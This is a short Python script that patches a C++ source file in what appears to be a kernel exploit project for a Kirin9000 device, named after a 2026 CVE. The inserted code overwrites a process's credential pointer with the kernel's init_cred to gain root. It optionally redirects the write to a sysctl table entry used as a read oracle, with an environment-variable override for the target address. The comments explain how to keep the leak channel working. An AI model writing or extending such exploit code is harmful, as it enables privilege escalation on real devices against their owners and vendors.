#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Add GLK_L5_ORACLE_T=<hex> (index-based patch; the cred block lost its
leading indentation in an earlier edit)."""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

a = s.index('const int32_t cred_ok =')
b = s.index('"L5: cred=init_cred");')
c = b + len('"L5: cred=init_cred");')

NEW = '''/* GLK_L5_ORACLE_T moves the store off boot_id's own entry: its +0x14 is
             * `mode`, and clobbering that makes /proc/.../boot_id return EACCES,
             * which kills the read channel.  The random_table[] entry right
             * after boot_id is `uuid` -- same proc_do_uuid handler, same 0444 --
             * and its `data` field sits 0x40 further along when
             * sizeof(struct ctl_table) == 0x40. */
            uintptr_t l5_store_target =
                    l5_oracle ? bootid_alias + 8
                              : child_task + ghostlock::profile::task_cred_off();
            if (const char *tsp = std::getenv("GLK_L5_ORACLE_T")) {
                l5_store_target =
                        static_cast<uintptr_t>(std::strtoull(tsp, nullptr, 16));
                pr_info("L5 oracle: store target overridden -> 0x%016zx\\n",
                        l5_store_target);
            }
            const int32_t cred_ok =
                    l5_write(l5_store_target,
                             l5_oracle ? l5_oracle_v2
                                       : session.addresses.data_alias(
                                             session.addresses.init_cred_image_addr()),
                             "L5: cred=init_cred");'''

s = s[:a] + NEW + s[c:]
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('ORACLE_T added')
